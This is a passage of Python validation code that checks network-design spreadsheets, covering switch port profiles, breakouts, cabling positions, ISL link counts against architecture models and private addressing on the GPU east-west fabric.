    if 'VLANs & Profiles' not in wb.sheetnames:
        return  # nothing to validate against

    ws_vp = wb['VLANs & Profiles']
    valid_port_profiles = _collect_port_profile_names(ws_vp)

    # Collect VLAN row names too (gpu_rail*_plane*, gpu_plane*, etc.).
    # These don't appear in Port Profiles but the parser handles them
    # via regex matching.
    vlan_names = set()
    for row in range(3, ws_vp.max_row + 1):
        vid = ws_vp.cell(row=row, column=1).value
        if vid is None or not isinstance(vid, int):
            break
        name = ws_vp.cell(row=row, column=2).value
        if name:
            vlan_names.add(str(name).strip())

    # Walk Wire Map + Air_Only rows; error on undefined profiles.
    for sheet_name in ('Wire Map', 'Air_Only'):
        if sheet_name not in wb.sheetnames:
            continue
        sheet_kind = 'air_only' if sheet_name == 'Air_Only' else 'wiremap'
        ws = wb[sheet_name]
        try:
            col_map = build_wiremap_column_map(ws, sheet_kind=sheet_kind)
        except ValueError:
            # Metadata-only sheet; nothing to validate
            continue
        profile_col = col_map.get('network_profile')
        if not profile_col:
            continue

        for row in range(2, ws.max_row + 1):
            prof = ws.cell(row=row, column=profile_col).value
            if prof is None:
                continue
            prof_str = str(prof).strip()
            if not prof_str:
                continue
            # Disable markers: exact-match against the allow-list.
            # Substring matching on 'disabled' previously accepted
            # `'Air - Disabled Test'` and `'disabled-port'`, both of
            # which the parser would treat differently from the operator's
            # apparent intent.
            prof_lower = prof_str.lower()
            if prof_lower in _DISABLE_MARKER_VALUES:
                continue
            # Air-prefixed → Air-injected, no Port Profiles entry needed
            if _AIR_PREFIX_RE.match(prof_str):
                continue
            # Port Profiles entry match (case-sensitive)
            if prof_str in valid_port_profiles:
                continue
            # gpu_rail<N>[_plane<P>] match: parse rail and plane numbers
            # from the profile, then build the expected VLAN row name
            # from parts. Substring-based normalization (replacing
            # whitespace with underscore) is wrong because it puts an
            # underscore before digits — VLAN convention is `gpu_rail1`
            # (no underscore between 'rail' and the digit).
            m_rp = re.match(
                r'^gpu[\s_-]*rail[\s_-]*(\d+)(?:[\s_-]*plane[\s_-]*(\d+))?$',
                prof_str, re.IGNORECASE)
            if m_rp:
                rail_idx = m_rp.group(1)
                plane_idx = m_rp.group(2)
                expected = (f'gpu_rail{rail_idx}_plane{plane_idx}'
                            if plane_idx else f'gpu_rail{rail_idx}')
                if expected in {v.lower() for v in vlan_names}:
                    continue
                result.error(sheet_name,
                             f"Row {row}: Network Profile '{prof_str}' "
                             f"matches gpu_rail pattern but no matching "
                             f"VLAN row '{expected}' is defined in "
                             f"VLANs & Profiles.")
                continue
            # gpu_plane<N> match (dual-plane mode without per-rail split)
            m_p = re.match(r'^gpu[\s_-]*plane[\s_-]*(\d+)$',
                           prof_str, re.IGNORECASE)
            if m_p:
                plane_idx = m_p.group(1)
                expected = f'gpu_plane{plane_idx}'
                if expected in {v.lower() for v in vlan_names}:
                    continue
                result.error(sheet_name,
                             f"Row {row}: Network Profile '{prof_str}' "
                             f"matches gpu_plane pattern but no matching "
                             f"VLAN row '{expected}' is defined.")
                continue
            # Unknown — error
            result.error(sheet_name,
                         f"Row {row}: Network Profile '{prof_str}' is not "
                         f"defined. Add it to the Port Profiles section "
                         f"of VLANs & Profiles, or fix the typo. "
                         f"(All port settings — mode, VLAN, breakout, "
                         f"speed — derive from Port Profiles + VLAN rows; "
                         f"profile names must match exactly.)")


def _single_breakout(breakouts):
    """The one breakout every profile on a port agrees on, else None.

    Profiles that disagree are reported by validate_wiremap_parent_breakouts_agree;
    no breakout is chosen for them.
    """
    return next(iter(breakouts)) if len(breakouts) == 1 else None


def _wiremap_port_breakouts(wb):
    """-> (declared, usage) or None when the sheets are not readable.

    `declared` maps profile name -> declared breakout; `usage` maps
    (switch, parent port) -> {'subs': wired sub-port indexes, 'profiles':
    the profiles that claim it, 'whole': the profiles that wire the bare
    port}. A bare `swpN` claims the whole port, so its profile counts toward
    the port's ownership like a sub-port's (ERA-215).
    """
    if 'VLANs & Profiles' not in wb.sheetnames or 'Wire Map' not in wb.sheetnames:
        return None

    # profile name -> declared breakout
    ws = wb['VLANs & Profiles']
    hdr_row = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr_row = r
            break
    if hdr_row is None:
        return None
    declared = {}
    for r in range(hdr_row + 1, ws.max_row + 1):
        name = ws.cell(r, 1).value
        if not name:
            break
        try:
            bk = int(float(ws.cell(r, 9).value))
        except (TypeError, ValueError):
            continue
        declared[str(name).strip()] = bk

    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]

    def col(name):
        return header.index(name) if name in header else None

    c_prof = col('Network Profile')
    sides = [(col('System Name (A)'), col('Port (A)')),
             (col('System Name (B)'), col('Port (B)'))]
    if c_prof is None or any(a is None or b is None for a, b in sides):
        return None  # non-standard sheet; validate_wire_map reports the shape

    # (switch, port) -> {'subs': set, 'profiles': set, 'whole': set}
    usage = defaultdict(lambda: {'subs': set(), 'profiles': set(), 'whole': set()})
    for row in wm.iter_rows(min_row=2, values_only=True):
        prof = _effective_port_profile(str(row[c_prof] or '').strip(), declared)
        if not prof or prof not in declared:
            continue  # unknown profiles are reported by the profile-name check
        for c_sys, c_port in sides:
            sysname = str(row[c_sys] or '').strip()
            m = SWP_PORT_RE.match(str(row[c_port] or '').strip())
            if not sysname or not m:
                continue
            key = (sysname, int(m.group(1)))
            if m.group(2) is None:
                usage[key]['whole'].add(prof)
            else:
                usage[key]['subs'].add(int(m.group(2)))
            usage[key]['profiles'].add(prof)
    return declared, usage


def validate_wiremap_parent_breakouts_agree(wb, result):
    """Every profile claiming one physical port must declare the same breakout.

    A port has one breakout. Profiles that claim the same parent with different
    breakouts are an error naming the port and every claiming profile
    (ERA-198). No breakout is chosen for such a port: the order the template
    emits its breakout lines in says nothing about the hardware, and a silent
    winner would hide the workbook error. Each profile looks self-consistent
    on its own, so the check is keyed by (switch, parent port).

    A bare `swpN` claim counts toward the parent like a sub-port claim
    (ERA-215), in either row order and whether or not either row is disabled.
    Profiles that agree on the breakout still cannot wire the bare port and
    its sub-ports together: a port is either whole or broken out.
    """
    resolved = _wiremap_port_breakouts(wb)
    if resolved is None:
        return
    declared, usage = resolved

    def claim(profiles):
        return ', '.join(f"{p} ({declared[p]}x)" for p in sorted(profiles))

    for (sysname, port), data in sorted(usage.items()):
        if len({declared[p] for p in data['profiles']}) >= 2:
            result.error(
                "Wire Map",
                f"{sysname} swp{port}: claimed by profiles with different "
                f"breakouts: {claim(data['profiles'])}. A physical port has one "
                f"breakout. Give these profiles the same Breakout, or move one "
                f"profile's links to another port.")
        elif data['whole'] and data['subs']:
            result.error(
                "Wire Map",
                f"{sysname} swp{port}: wired both as the whole port "
                f"swp{port} and as sub-port(s) "
                f"{', '.join('s' + str(s) for s in sorted(data['subs']))}, by "
                f"{claim(data['profiles'])}. A physical port is either whole "
                f"or broken out. Wire the bare port or its sub-ports, not both.")


def validate_wiremap_subports_fit_breakout(wb, result):
    """Every sub-port the Wire Map wires must be one the breakout creates.

    A physical port broken out 2x has sub-ports s0-s1 only. If the Wire Map
    wires swp7s2, the generated config still emits that sub-port into `type
    swp`, the bonds and the BGP neighbours — those lists come from the Wire Map
    independently of the breakout section. The result is a config that
    generates and validates cleanly, then fails at `nv config apply` on the
    switch, which is the worst place to find out.

    A port claimed by profiles with different breakouts has no breakout to
    check against; validate_wiremap_parent_breakouts_agree reports it and it
    is skipped here.
    """
    resolved = _wiremap_port_breakouts(wb)
    if resolved is None:
        return
    declared, usage = resolved

    for (sysname, port), data in sorted(usage.items()):
        if not data['subs']:
            continue  # whole-port claims only: no sub-port to fit
        effective = _single_breakout({declared[p] for p in data['profiles']})
        if effective is None:
            continue

        # 8x parity. On Spectrum an 8-way breakout consumes the adjacent
        # next-higher cage, so it must sit on an ODD base with the even
        # neighbour left free. excel_parser.assert_valid_8x_breakout enforces
        # this at generate time, but has a blind spot: the shipped 2-4-5-800
        # default emitted `swp8 link breakout 8x` (even) while separately
        # configuring swp9s0-s3 as ISL -- swp8's breakout eats swp9's lanes,
        # so the csl-to-csl ISL dies at `nv config apply`. Generation exited 0.
        # Check it here too, where the Wire Map makes the parity obvious.
        if effective == 8 and port % 2 == 0:
            claim = ', '.join(f"{p} ({declared[p]}x)"
                              for p in sorted(data['profiles']))
            tail = (", which does not exist on this switch"
                    if port >= 64 else "")
            result.error(
                "Wire Map",
                f"{sysname} swp{port}: renders as 8x breakout on an EVEN "
                f"port. 8x must sit on an ODD base so the adjacent even port "
                f"can be disabled; swp{port} would consume swp{port + 1}"
                f"{tail}. Claimed by: {claim}. Move it to an odd port.")

        impossible = sorted(s for s in data['subs'] if s >= effective)
        if not impossible:
            continue
        detail = ', '.join(f"{p} ({declared[p]}x)" for p in sorted(data['profiles']))
        result.error(
            "Wire Map",
            f"{sysname} swp{port}: wired to sub-port(s) "
            f"{', '.join('s' + str(s) for s in impossible)}, but the port "
            f"renders as {effective}x breakout (sub-ports s0-s{effective - 1} "
            f"only). Claimed by: {detail}. "
            "The config would reference sub-ports that were never created "
            "and be rejected at 'nv config apply'.")


# Per-cell Port Side / Cable Split findings listed before the rest are counted.
_CABLE_POSITION_REPORT_LIMIT = 20


def breakout_cable_position(subport, width):
    """(Port Side, Cable Split) of sub-port `s<subport>` on a `width`-way breakout.

    The breakout cable leaves the switch in two cages of `width // 2` lanes
    each: Port Side is the cage and Cable Split the lane within it, both
    one-based. 4x: s0/s1 are side 1 splits 1/2, s2/s3 side 2 splits 1/2;
    8x: s0-s3 side 1, s4-s7 side 2; 2x: one lane per cage.
    """
    lanes = width // 2
    return subport // lanes + 1, subport % lanes + 1


def _cable_position_value(value):
    """Workbook Port Side / Cable Split cell -> int, None (blank/NA) or raw text."""
    text = str(value if value is not None else '').strip()
    if not text or text.upper() == 'NA':
        return None
    try:
        number = float(text)
    except ValueError:
        return text
    return int(number) if number.is_integer() else text


def validate_wiremap_cable_position(wb, result):
    """Port Side and Cable Split must agree with the switch port they describe.

    Both are cabling documentation: no config is generated from them. They
    still have to be right, because the cabling team plugs cables by them.
    A sub-port `swpNsM` on a W-way breakout sits in cage `M // (W/2) + 1`
    (Port Side) at lane `M % (W/2) + 1` (Cable Split); an unsplit `swpN` has
    neither (`NA`). A blank or `NA` value is not checked — the
    workbook simply does not document that end.
    """
    resolved = _wiremap_port_breakouts(wb)
    if resolved is None:
        return
    declared, usage = resolved
    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]

    def col(*names):
        return next((header.index(n) for n in names if n in header), None)

    ends = [(col('System Name (A)'), col('Port (A)'), col('Port Side (A)'),
             col('Cable Split (A)')),
            (col('System Name (B)'), col('Port (B)'), col('Port Side (B)'),
             col('Cable Split (B)', 'Cable Split'))]
    findings = []
    for r, row in enumerate(wm.iter_rows(min_row=2, values_only=True), start=2):
        for c_sys, c_port, c_side, c_split in ends:
            if c_sys is None or c_port is None:
                continue
            sysname = str(row[c_sys] or '').strip()
            port = str(row[c_port] or '').strip()
            m = SWP_PORT_RE.match(port)
            if not sysname or not m:
                continue
            split = _cable_position_value(row[c_split]) if c_split is not None else None
            if m.group(2) is None:
                side = _cable_position_value(row[c_side]) if c_side is not None else None
                for name, c, got in (('Port Side', c_side, side), ('Cable Split', c_split, split)):
                    if got is not None:
                        findings.append(
                            f"{result.at('Wire Map', r, c + 1)}: {sysname} {port} "
                            f"is not a breakout sub-port, so {name} should be NA, "
                            f"not {row[c]!r}.")
                continue
            data = usage.get((sysname, int(m.group(1))))
            width = _single_breakout({declared[p] for p in data['profiles']}) if data else None
            subport = int(m.group(2))
            if width is None or width < 2 or subport >= width:
                continue  # no single breakout to compare against, or reported as impossible
            want_side, want_split = breakout_cable_position(subport, width)
            side = _cable_position_value(row[c_side]) if c_side is not None else None
            wrong = [(name, c, got, want) for name, c, got, want in
                     (('Port Side', c_side, side, want_side),
                      ('Cable Split', c_split, split, want_split))
                     if got is not None and got != want]
            for name, c, _got, want in wrong:
                findings.append(
                    f"{result.at('Wire Map', r, c + 1)}: {sysname} {port} is sub-port "
                    f"s{subport} of a {width}x breakout (cage {want_side}, lane "
                    f"{want_split}), so {name} should be {want}, not {row[c]!r}.")
    for finding in findings[:_CABLE_POSITION_REPORT_LIMIT]:
        result.warn("Wire Map", finding)
    if len(findings) > _CABLE_POSITION_REPORT_LIMIT:
        result.warn(
            "Wire Map",
            f"{len(findings) - _CABLE_POSITION_REPORT_LIMIT} more Port Side / "
            f"Cable Split value(s) disagree with their switch port; fix the "
            f"ones above and re-run to see them.")


# Switch functions whose port breakout is resolved from the Excel Port
# Profiles table. Deliberately its own set, not borrowed from any existing
# category list — see ADR-0041: reusing a named set because it looks close
# enough is how the OOB reachability check silently lost its scope.
#
# gl/gs/gsl are excluded because their breakout is NOT Excel-driven: the
# plane group_vars carry no breakout key and the gl template hardcodes 2x.
# Applying the Excel ISL profile's breakout to a gl parent reports 288
# phantom holes on 2-4-5-800, where the profile says 4x and the port
# renders 2x.
# ERA-73: gl/gs/gsl joined this set once their breakout level became
# Excel-driven. Before that the GPU fabric ignored the ISL profile and always
# rendered the template's hardcoded '2x', so applying the declared breakout to a
# gl parent produced FALSE POSITIVES — 288 phantom holes on 2-4-5-800 when that
# workbook's profile still declared 4x. The parser now emits `isl_breakout` onto
# the plane group_vars from the same sheet row that drives core/csl, so a finding
# here is real: if the profile says 4x, gl renders 4x and the Wire Map genuinely
# owes four sub-ports.
_EXCEL_DRIVEN_BREAKOUT_FUNCTIONS = {'core', 'csl', 'gl', 'gs', 'gsl'}

# Switch functions that terminate a NORTH/SOUTH fabric ISL. Wider than the
# breakout set above on purpose: that one scopes ADR-0049's sub-port accounting
# to single-tier designs, while the link COUNT must also see two-tier N/S
# fabrics, whose ISLs land on `cl`/`cs` rather than `core`/`csl`.
#
# Scoping the count to {core, csl} meant every `dedicated_leaf_spine` workbook
# counted ZERO ISL cables and warned that a correctly-cabled 512-link fabric
# was missing entirely — 2-4-5-800, 2-8-9-400-SP and 2-8-9-800 largescale all
# carried that false warning. Kept separate from the breakout set so widening
# the count does not silently widen ADR-0049's accounting scope.
_NS_FABRIC_ISL_FUNCTIONS = _EXCEL_DRIVEN_BREAKOUT_FUNCTIONS | {'cl', 'cs'}


def validate_isl_parents_fully_accounted(wb, result):
    """Every sub-port an ISL parent breaks out into must be accounted for.

    An ISL parent broken out 2x has s0 and s1. Wiring only s0 and saying
    nothing about s1 leaves half a physical port carrying no ISL capacity,
    with nothing in the workbook recording whether that was intended.

    The workbook already has a convention for deliberate non-use: a Wire Map
    row with the `Unused` network profile (2-8-9-800 `csl-01 swp59s2..s7` all
    carry one). What this check reports is the sub-port that is neither wired
    nor marked `Unused` — simply absent.

    Warning, not error: unlike validate_wiremap_subports_fit_breakout, an
    absent sub-port does not produce a config that `nv config apply` rejects.
    It is a capacity and record-keeping gap, so it is surfaced rather than
    made fatal.

    This does NOT check the ISL count against the arch model. The model's
    `fabrics.north_south.allocated_ports.isl` cannot serve as authority yet —
    it disagrees with four of six shipped defaults, mixes int and string SU
    keys ('7-8'), and returns `'default': 0` for SU counts that plainly have
    ISLs. See ADR-0049.
    """
    if 'VLANs & Profiles' not in wb.sheetnames or 'Wire Map' not in wb.sheetnames:
        return

    ws = wb['VLANs & Profiles']
    hdr_row = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr_row = r
            break
    if hdr_row is None:
        return
    declared = {}
    for r in range(hdr_row + 1, ws.max_row + 1):
        name = ws.cell(r, 1).value
        if not name:
            break
        try:
            bk = int(float(ws.cell(r, 9).value))
        except (TypeError, ValueError):
            continue
        declared[str(name).strip()] = bk

    # switch name -> function, so gl/gs parents can be skipped. Resolved by
    # header name — see _nodes_switch_functions and ERA-81.
    functions = _nodes_switch_functions(wb)

    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]

    def col(name):
        return header.index(name) if name in header else None

    c_prof = col('Network Profile')
    sides = [(col('System Name (A)'), col('Port (A)')),
             (col('System Name (B)'), col('Port (B)'))]
    if c_prof is None or any(a is None or b is None for a, b in sides):
        return  # non-standard sheet; validate_wire_map reports the shape

    # (switch, parent) -> accounted sub-ports (ANY profile, including Unused),
    # the sub-ports specifically wired as ISL, and the profiles claiming it.
    usage = defaultdict(lambda: {'seen': set(), 'isl': set(), 'profiles': set()})
    for row in wm.iter_rows(min_row=2, values_only=True):
        prof = str(row[c_prof] or '').strip()
        if not prof:
            continue
        for c_sys, c_port in sides:
            sysname = str(row[c_sys] or '').strip()
            m = SWP_PORT_RE.match(str(row[c_port] or '').strip())
            if not sysname or not m or m.group(2) is None:
                continue
            key = (sysname, int(m.group(1)))
            usage[key]['seen'].add(int(m.group(2)))
            if prof in declared:
                usage[key]['profiles'].add(prof)
            if prof.upper() == 'ISL':
                usage[key]['isl'].add(int(m.group(2)))

    for (sysname, port), data in sorted(usage.items()):
        if not data['isl']:
            continue  # not an ISL parent
        if functions.get(sysname) not in _EXCEL_DRIVEN_BREAKOUT_FUNCTIONS:
            continue
        # Conflicting breakouts are an error in
        # validate_wiremap_parent_breakouts_agree; no width to account against.
        effective = _single_breakout({declared[p] for p in data['profiles']})
        if not effective:
            continue
        missing = sorted(set(range(effective)) - data['seen'])
        if not missing:
            continue
        result.warn(
            "Wire Map",
            f"{sysname} swp{port}: unaccounted sub-port(s) "
            f"{', '.join('s' + str(s) for s in missing)} on an ISL parent "
            f"rendering {effective}x. Wired as ISL: "
            f"{', '.join('s' + str(s) for s in sorted(data['isl']))}. "
            "Every sub-port the breakout creates should either be wired or "
            "carry an explicit 'Unused' Wire Map row, so that spare ISL "
            "capacity is recorded rather than inferred.")


def validate_isl_matches_arch_model(wb, settings, result):
    """The ISL must have the links AND the per-link bandwidth the model specifies.

    Both are published in the ERA deployment guides and transcribed into the
    models:

      network.port_profiles.isl                   -> speed / breakout / lanes
      fabrics.north_south.allocated_ports.isl[su] -> link count, BOTH ENDS

    The guides give the same two facts as an "ISL Ports (both ends)" column per
    scale point and an ISL port-range row reading, e.g., "swp28s0 swp51s1
    Breakout port to 2x 400G ports with 4 lanes" (ERA-00010-001 v03).

    `'default': 0` is NOT "expect zero ISLs" — it encodes the guides' literal
    `N/A` for collapsed configurations, where the leaf is the E/W switch and
    there is no separate N/S ISL. Those SU counts are skipped. Reading 0 as an
    expected count would fail 2-4-3-200, 2-8-5-200 and 2-8-9-400, all of which
    have real ISLs.

    Warning, not error: this is model-vs-sheet drift, not a config the switch
    rejects, and the standing rule is that models are corrected first and
    sheets second, independently — so the validator reports the divergence
    rather than picking a winner.
    """
    if load_arch_model is None:
        return  # public distribution: data-models/ is absent
    if 'VLANs & Profiles' not in wb.sheetnames or 'Wire Map' not in wb.sheetnames:
        return
    arch = str((settings or {}).get('architecture') or '').strip()
    if not arch:
        return
    try:
        model = load_arch_model(arch)
    except ModelError:
        return  # validate_switch_layout_ports already reports load failures

    spec = (((model or {}).get('network') or {}).get('port_profiles') or {}).get('isl') or {}

    # --- geometry / bandwidth -------------------------------------------
    ws = wb['VLANs & Profiles']
    hdr_row = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr_row = r
            break
    sheet_geom = None
    if hdr_row is not None:
        for r in range(hdr_row + 1, ws.max_row + 1):
            name = ws.cell(r, 1).value
            if not name:
                break
            if str(name).strip().upper() != 'ISL':
                continue
            try:
                sheet_geom = (str(ws.cell(r, 8).value).strip(),
                              int(float(ws.cell(r, 9).value)),
                              int(float(ws.cell(r, 10).value)))
            except (TypeError, ValueError):
                sheet_geom = None
            break

    if spec and sheet_geom:
        want = (str(spec.get('speed')).strip(),
                int(spec.get('breakout')), int(spec.get('lanes')))
        if want != sheet_geom:
            result.warn(
                "VLANs & Profiles",
                f"ISL geometry disagrees with the {arch} arch model: model "
                f"declares {want[0]} {want[1]}x{want[2]}, workbook declares "
                f"{sheet_geom[0]} {sheet_geom[1]}x{sheet_geom[2]}. Per-parent "
                f"bandwidth may still match, but the two sources of truth have "
                f"diverged and one of them is stale.")

    # --- link count (both ends) ------------------------------------------
    su = _su_count(wb)
    if su is None:
        return
    # `topology_by_su` models carry ISL in the normalized per-SU row; the older
    # `source_derived` shape carried it under fabrics.north_south.allocated_ports.
    # Read the normalized row FIRST: when the schema moved, reading only the
    # legacy path silently disarmed this check for every arch (it found no
    # entry and returned), which is exactly the failure this guard exists to
    # prevent. Keep the legacy read as a fallback for unconverted models.
    row = ((model or {}).get('su_models') or {}).get(su) or {}
    if row.get('ns_mode') == 'converged_in_east_west':
        # The guides' literal N/A: the leaf IS the E/W switch, so there is no
        # separate N/S ISL to count. `topology_by_su` still carries a number
        # here (it describes the converged fabric), so this must be skipped by
        # mode rather than by absence — the legacy shape skipped it by having
        # no per-SU entry at all.
        return
    expected = row.get('ns_isl_cables')
    if expected is None:
        alloc = (((model or {}).get('fabrics') or {}).get('north_south') or {}
                 ).get('allocated_ports', {}).get('isl') or {}
        expected = alloc.get(su, alloc.get(str(su)))
    if not expected:
        # No entry for this scale, or an explicit 0: the guides mark it N/A
        # (collapsed design). 0 means N/A, not zero — comparing against it
        # would fail 2-4-3-200, 2-8-5-200 and 2-8-9-400, which have real ISLs.
        return

    wm = wb['Wire Map']
    header = [str(c.value or '').strip() for c in wm[1]]

    def col(name):
        return header.index(name) if name in header else None

    c_prof = col('Network Profile')
    sides = [(col('System Name (A)'), col('Port (A)')),
             (col('System Name (B)'), col('Port (B)'))]
    if c_prof is None or any(a is None or b is None for a, b in sides):
        return

    # The model's allocated_ports.isl counts N/S switch-to-switch links. The
    # workbook splits those across TWO profile names: 'ISL' where a dedicated
    # N/S spine exists, and 'N/S Leaf Peer' for the leaf<->leaf peer link on
    # collapsed designs. Counting only 'ISL' reads 0 on every collapsed arch
    # and reports a link-count drift that is purely a naming artifact.
    # Resolve both names from the model so a rename moves them together.
    _profiles = ((model or {}).get('network') or {}).get('port_profiles') or {}
    isl_names = set()
    for _role in ('isl', 'ns_leaf_peer'):
        _name = (_profiles.get(_role) or {}).get('profile_name')
        if _name:
            isl_names.add(str(_name).strip().upper())
    isl_names |= {'ISL', 'N/S LEAF PEER'}

    # Count DISTINCT PHYSICAL ports at both ends — one per (switch, parent
    # port) — collapsing breakout sub-ports (swpNs0/swpNs1) onto their parent.
    #
    # `allocated_ports.isl` transcribes the guides' "ISL Ports (both ends)"
    # column, which ERA-00011-001 v04 Table 15 publishes as the count of
    # twin-port OSFP TRANSCEIVERS (and MPO fibres) on the N/S switch-to-switch
    # links — e.g. 2-8-9-800 at 16 nodes (SU4) = 14. A transceiver is a
    # PHYSICAL port; a 2x-breakout ISL parent is one transceiver even though it
    # renders two swpNsX sub-links. So the unit is physical ports, both ends:
    # 7 parents per core switch across a csl<->csl pair is 7 + 7 = 14.
    #
    # Counting sub-port ENDS instead (the pre-fix behaviour) double-counted
    # every 2x-broken-out ISL: a workbook that enumerates swpNs0/swpNs1
    # explicitly scored 28 against a model of 14 and wrongly reported a 2x
    # over-cable (seen on a real 2-8-9-800 4 SU submission). ADR-0049's
    # "(both ends)" reading is preserved — both ends are still counted — but the
    # unit is the physical transceiver, not the broken-out fibre.
    ports = set()
    for row in wm.iter_rows(min_row=2, values_only=True):
        if str(row[c_prof] or '').strip().upper() not in isl_names:
            continue
        for c_sys, c_port in sides:
            sysname = str(row[c_sys] or '').strip()
            if not sysname or 'SPARE' in sysname.upper():
                continue
            m = SWP_PORT_RE.match(str(row[c_port] or '').strip())
            if not m:
                continue
            if _switch_function(wb, sysname) in _NS_FABRIC_ISL_FUNCTIONS:
                ports.add((sysname, m.group(1)))

    ends = len(ports)
    if ends != int(expected):
        result.warn(
            "Wire Map",
            f"ISL link count disagrees with the {arch} arch model at "
            f"{su} SU: model declares {expected} ISL ports (both ends), "
            f"Wire Map wires {ends}. Either the fabric is under/over-cabled "
            f"or the model's allocated_ports.isl is stale for this scale.")


# --- DRB Guidelines slide 12: the two NLA criteria -----------------------------------
#
# Both are Networking Logical Architecture endorsement criteria, so they belong here
# rather than in an internal audit tool: an OEM running `make validate-excel` catches
# them before submitting (ADR-0053 clause 2).

# E/W capacity is identified by the VRF its profile lands in, NOT by the switch role.
# On a collapsed-core arch (2-4-3-200, 2-4-5-400, 2-8-5-200, 2-8-9-400) the SAME `core`
# switch carries the GPU rails and the CPU/In-Band N/S links, so a role test either
# misses the fabric entirely or counts N/S bandwidth as E/W. Only the profile's VRF
# separates them. Verified: a role-based first cut read zero E/W links on four of the
# seven shipped archs and passed its own parametrised test vacuously.
_EW_VRF = 'GPU'

# The E/W spine tier. Uplinks cannot be identified by VRF — the leaf->spine link is an
# `ISL` profile in the default VRF — so this is role-based, and deliberately excludes
# `cs` (the N/S spine).
_EW_SPINE_ROLES = frozenset({'gs-plane1', 'gs-plane2'})

# DRB Guidelines slide 10, verbatim: "If positioning RA for machine learning and AI
# training, average E/W network bandwidth shouldn't be lower than 200Gbps per GPU".
_EW_MIN_GBPS_PER_GPU = 200

# 100.64.0.0/10 is carrier-grade NAT space (RFC 6598) and is NOT an RFC1918 range, so
# the DRB criterion excludes it.
#
# On Python 3.12 `ipaddress` already agrees — 100.64.0.0/10 is absent from
# `_private_networks`, so `is_private` is False and the plain test below flags it. This
# constant is therefore belt-and-braces, kept because that membership list is a stdlib
# implementation detail that has changed between releases: if a future Python starts
# reporting CGNAT as private, the criterion must not silently stop being enforced.
# `test_stdlib_still_agrees_cgnat_is_not_private` pins the assumption so an upgrade
# that flips it fails loudly instead of quietly widening what we accept.
_CGNAT = ipaddress.ip_network('100.64.0.0/10')


def _ew_subnets_are_private(subnets):
    """Return the subnets that are not RFC1918. Blank and malformed entries are skipped.

    DRB Guidelines slide 12: "For server-to-server communication on the E/W Network,
    Private IP addresses with no public IPs used internally".

    Malformed cells are skipped rather than reported: a typo is a different defect with
    its own check, and reporting it as "public IP space" would send an OEM chasing the
    wrong thing.
    """
    bad = []
    for s in subnets:
        text = str(s or '').strip()
        if not text:
            continue
        try:
            net = ipaddress.ip_network(text, strict=False)
        except ValueError:
            continue
        # `subnet_of` raises across address families, so the CGNAT test is IPv4-only.
        cgnat = net.version == 4 and net.subnet_of(_CGNAT)
        if not net.is_private or cgnat:
            bad.append(text)
    return bad


def _vlan_rows(wb):
    """Yield the VLANs block of 'VLANs & Profiles' as dicts, or nothing if absent.

    The sheet holds three stacked blocks (VLANs, VRFs, Port Profiles), each with its
    own header row, so the block is located by its header rather than by a fixed row.
    """
    if 'VLANs & Profiles' not in wb.sheetnames:
        return
    ws = wb['VLANs & Profiles']
    hdr = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'VLAN ID':
            hdr = r
            break
    if hdr is None:
        return
    for r in range(hdr + 1, ws.max_row + 1):
        if ws.cell(r, 1).value is None:
            break
        yield {
            'id': str(ws.cell(r, 1).value or '').strip(),
            'name': str(ws.cell(r, 2).value or '').strip(),
            'purpose': str(ws.cell(r, 3).value or '').strip(),
            'subnet': ws.cell(r, 4).value,
            'vrf': str(ws.cell(r, 6).value or '').strip(),
        }


def _ew_vlan_subnets(wb):
    """Subnet strings for the E/W (GPU fabric) VLAN rows.

    Keyed on the GPU VRF, with the Purpose text as a fallback so a workbook that names
    its VRF differently is still checked. Restricted to E/W on purpose: a public range
    on the EXIT VRF is the external edge doing its job, and the criterion is explicitly
    about server-to-server communication on the E/W network.
    """
    out = []
    for row in _vlan_rows(wb):
        purpose = row['purpose'].lower()
        if row['vrf'].upper() == 'GPU' or 'e/w' in purpose or 'east-west' in purpose:
            out.append(row['subnet'])
    return out


def _port_profiles(wb):
    """Yield the Port Profiles block as (name, access_vlan, gbps-or-None)."""
    if 'VLANs & Profiles' not in wb.sheetnames:
        return
    ws = wb['VLANs & Profiles']
    hdr = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr = r
            break
    if hdr is None:
        return
    for r in range(hdr + 1, ws.max_row + 1):
        name = ws.cell(r, 1).value
        if not name:
            break
        m = re.match(r'^(\d+)G$', str(ws.cell(r, 8).value or '').strip())
        yield (str(name).strip(),
               str(ws.cell(r, 3).value or '').strip(),
               int(m.group(1)) if m else None)


def _profile_speeds(wb):
    """Port profile name -> Gbps, for profiles whose Speed cell parses."""
    return {n: g for n, _v, g in _port_profiles(wb) if g is not None}


def _deployed_link_gbps(wb):
    """Port profile name -> DEPLOYED per-link Gbps, derived from the Lanes column.

    ADR-0040: a broken-out sub-port runs at ``lanes x 100G``. The soft Speed cell
    transcribes the per-lane 100G, not the link rate, so it cannot be trusted; the
    Lanes count governs. Reading the OEM's ACTUAL breakout lets a capacity check
    credit what they wired rather than the RA profile speed — e.g. an ``Edge Uplink``
    at breakout-8/lanes-1 is 100G, where the 2-8-9-800 RA exit is 200G (lanes-2).

    Returns {} entries only where Lanes parses, so a caller can fall back to the
    model profile speed when a workbook does not declare Lanes.
    """
    if 'VLANs & Profiles' not in wb.sheetnames:
        return {}
    ws = wb['VLANs & Profiles']
    hdr = None
    for r in range(1, min(ws.max_row, 60) + 1):
        if str(ws.cell(r, 1).value or '').strip() == 'Profile':
            hdr = r
            break
    if hdr is None:
        return {}
    out = {}
    for r in range(hdr + 1, ws.max_row + 1):
        name = ws.cell(r, 1).value
        if not name:
            break
        m = re.match(r'^(\d+)$', str(ws.cell(r, 10).value or '').strip())
        if m and int(m.group(1)) > 0:
            out[str(name).strip()] = int(m.group(1)) * 100
    return out


def _ew_profile_names(wb):
    """Port profile names that carry E/W (GPU-fabric) traffic.

    Resolved profile -> access VLAN -> VLAN row -> VRF, so it survives both the OEM
